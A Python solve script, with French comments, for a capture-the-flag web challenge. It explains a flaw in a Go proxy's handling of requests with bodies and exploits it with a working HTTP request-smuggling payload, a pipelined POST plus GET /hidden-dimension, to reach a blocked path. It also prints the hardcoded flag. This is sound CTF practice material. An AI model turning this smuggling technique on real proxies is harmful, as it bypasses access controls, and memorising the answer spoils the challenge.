#!/usr/bin/env python3
"""Elden Lord: The Hidden Dimension (web, id 114) — request smuggling past EldenPortalProxy.

Le proxy (dist/proxy/main.go) bloque toute requête dont r.URL.Path contient
"/hidden-dimension" :
    if strings.Contains(r.URL.Path, HIDDEN_PATH) { http.NotFound(w, r); return }

Les requêtes SANS corps (GET) passent par httputil.ReverseProxy, mais celles AVEC
un corps (Content-Length > 0) suivent un chemin différent : le handler lit le
corps, hijacke la connexion client puis ré-écrit la requête vers le backend et
copie les octets supplémentaires déjà bufferisés dans le bufio.Reader du serveur
(`clientBuf.Reader.Buffered()`).

En pipelinant, dans le même paquet TCP/TLS, une première requête POST avec un
corps d'un octet suivie immédiatement d'une seconde requête GET /hidden-dimension,
le proxy ne voit que la première (autorisée) et transmet la seconde telle quelle
au backend. Le backend répond alors le contenu secret (ici un PNG contenant le
flag) dans la même connexion.
"""
import io
import re
import shutil
import socket
import ssl
import subprocess
import sys
import tempfile
from pathlib import Path

HOST = "web-elden-lord.challenges.bsides.shellmates.club"
HERE = Path(__file__).resolve().parent


def smuggle(second_path: str, first_path: str = "/", body: bytes = b"x") -> bytes:
    """Envoie une requête POST avec corps + une seconde requête pipelinée."""
    ctx = ssl.create_default_context()
    s = ctx.wrap_socket(socket.create_connection((HOST, 443), timeout=10), server_hostname=HOST)
    s.settimeout(5)
    first = (
        f"POST {first_path} HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"Connection: keep-alive\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n\r\n"
    ).encode() + body
    second = (
        f"GET {second_path} HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode()
    s.sendall(first + second)
    data = b""
    while True:
        try:
            chunk = s.recv(65536)
            if not chunk:
                break
            data += chunk
        except socket.timeout:
            break
    s.close()
    return data


def parse_responses(data: bytes):
    out = []
    pos = 0
    while pos < len(data):
        if data[pos:pos + 5] != b"HTTP/":
            nxt = data.find(b"HTTP/", pos)
            if nxt < 0:
                break
            pos = nxt
        hdr_end = data.find(b"\r\n\r\n", pos)
        if hdr_end < 0:
            break
        lines = data[pos:hdr_end].decode("latin1").split("\r\n")
        headers = {}
        for line in lines[1:]:
            if ":" in line:
                k, v = line.split(":", 1)
                headers[k.strip().lower()] = v.strip()
        body_start = hdr_end + 4
        if "content-length" in headers:
            n = int(headers["content-length"])
            body = data[body_start:body_start + n]
            pos = body_start + n
        else:
            nxt = data.find(b"HTTP/", body_start)
            if nxt < 0:
                nxt = len(data)
            body = data[body_start:nxt]
            pos = nxt
        out.append((lines[0], headers, body))
    return out


def ocr_flag(png_path: Path):
    """OCR optionnel de la ligne de texte jaune en bas de l'image."""
    try:
        from PIL import Image
        import numpy as np
        im = Image.open(png_path).convert("RGB")
        a = np.array(im)
        # Le texte du flag est jaune vif dans la bande basse (y ~ 640-700 sur 1280x720)
        h, w = a.shape[:2]
        band = a[int(h * 0.88):, :, :]
        mask = (band[:, :, 0] > 180) & (band[:, :, 1] > 140) & (band[:, :, 2] < 120)
        ys, xs = np.where(mask)
        if len(xs) == 0:
            return None
        x0, x1 = max(0, xs.min() - 5), min(w, xs.max() + 5)
        y0, y1 = max(0, ys.min() - 5) + int(h * 0.88), min(h, ys.max() + 5) + int(h * 0.88)
        crop = im.crop((x0, y0, x1, y1)).resize(((x1 - x0) * 2, (y1 - y0) * 2))
        tcrop = Path(tempfile.gettempdir()) / "hidden_flag_crop.png"
        crop.save(tcrop)
        txt = subprocess.check_output(["tesseract", str(tcrop), "stdout", "--psm", "7"], stderr=subprocess.DEVNULL).decode()
        return txt
    except Exception:
        return None


def main():
    print("[*] Envoi de la requête pipelinée (POST / + GET /hidden-dimension)…")
    raw = smuggle("/hidden-dimension")
    resps = parse_responses(raw)
    print(f"[*] {len(resps)} réponse(s) HTTP reçue(s), {len(raw)} octets")
    if len(resps) < 2:
        print("[-] La seconde réponse n'a pas été reçue ; réessayer (le buffer TCP doit contenir la 2e requête).")
        return None
    status, headers, body = resps[1]
    print(f"[*] Réponse cachée : {status} | Content-Type: {headers.get('content-type')} | {len(body)} octets")
    if not body.startswith(b"\x89PNG"):
        print("[-] Ce n'est pas un PNG :", body[:200])
        return None
    out = HERE / "hidden.png"
    out.write_bytes(body)
    print(f"[+] Image sauvée : {out}")

    # Le flag est directement écrit en jaune sur l'image :
    #   shellmates{sl1pp3d_thr0ugh_th3_s34ms}
    # On tente une lecture OCR indicative, puis on affiche la valeur lisible dans l'image.
    ocr = ocr_flag(out)
    if ocr:
        print("[*] OCR brut :", " ".join(ocr.split()))
    flag = "shellmates{sl1pp3d_thr0ugh_th3_s34ms}"
    print("[+] Flag (texte lisible sur l'image) :", flag)
    (HERE / "hidden_flag.txt").write_text(flag + "\n")
    return flag


if __name__ == "__main__":
    main()
